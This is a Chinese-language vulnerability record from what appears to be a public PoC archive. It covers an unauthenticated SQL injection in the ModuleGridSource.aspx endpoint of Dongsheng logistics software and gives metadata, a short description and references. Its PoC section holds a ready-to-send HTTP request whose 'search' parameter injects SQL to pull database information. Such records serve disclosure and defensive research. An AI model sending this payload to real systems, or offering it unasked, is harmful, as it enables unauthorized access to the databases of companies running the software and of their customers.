---
title: 东胜物流软件 /Modules/ModuleGridSource.aspx list SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入
vendor: 东胜
product: 东胜物流软件
published: '2026-04-17'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/GI4zCig4g6_I69vaU52i58_gtqoFVnqsFD9Ump72DXoEMJ4O0B42RYagMcs5F-xJlPXa1v38ndFop4RAN82sdBAqdbw8WxA0tQLe5FzaorYaYygXR6lBsxIm96Y
references:
- https://mrxn.net/jswz/dongsheng-Modules-ModuleGridSource-sqli.html
- https://www.gm7.org/archives/45043
- https://zone.ci/secarticles/wx/502817.html
- https://cn-sec.com/archives/5037981.html
- https://www.ddpoc.com/DVB-2025-10447.html
- https://nosec.org/m/share/5901.html
- https://github.com/mr-xn/penetration_testing_poc
- https://cn-sec.com/archives/900243.html
---

# 东胜物流软件 /Modules/ModuleGridSource.aspx list SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GI4zCig4g6_I69vaU52i58_gtqoFVnqsFD9Ump72DXoEMJ4O0B42RYagMcs5F-xJlPXa1v38ndFop4RAN82sdBAqdbw8WxA0tQLe5FzaorYaYygXR6lBsxIm96Y) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入
- **影响产品**：东胜物流软件
- **收录日期**：2026-04-17
- **PoC 状态**：Public

## 描述

东胜物流软件是青岛东胜伟业软件有限公司一款集订单管理、仓库管理、运输管理等多种功能于一体的物流管理软件。东胜物流信息管理系统 /Modules/ModuleGridSource.aspx 接口存在SQL注入漏洞，未经身份验证的远程攻击者除了可以利用SQL 注入漏洞获取数据库中的信息

## PoC

```http
GET /Modules/ModuleGridSource.aspx?handle=list&search=name:a%')and+<@@VERSION-- HTTP/1.1
Host:
```

独立文件：[`pocs/2026/2026_东胜物流软件-modules-modulegridsource-aspx-list-sql-注入漏洞.http`](../../pocs/2026/2026_东胜物流软件-modules-modulegridsource-aspx-list-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://mrxn.net/jswz/dongsheng-Modules-ModuleGridSource-sqli.html
- https://www.gm7.org/archives/45043
- https://zone.ci/secarticles/wx/502817.html
- https://cn-sec.com/archives/5037981.html
- https://www.ddpoc.com/DVB-2025-10447.html
- https://nosec.org/m/share/5901.html
- https://github.com/mr-xn/penetration_testing_poc
- https://cn-sec.com/archives/900243.html
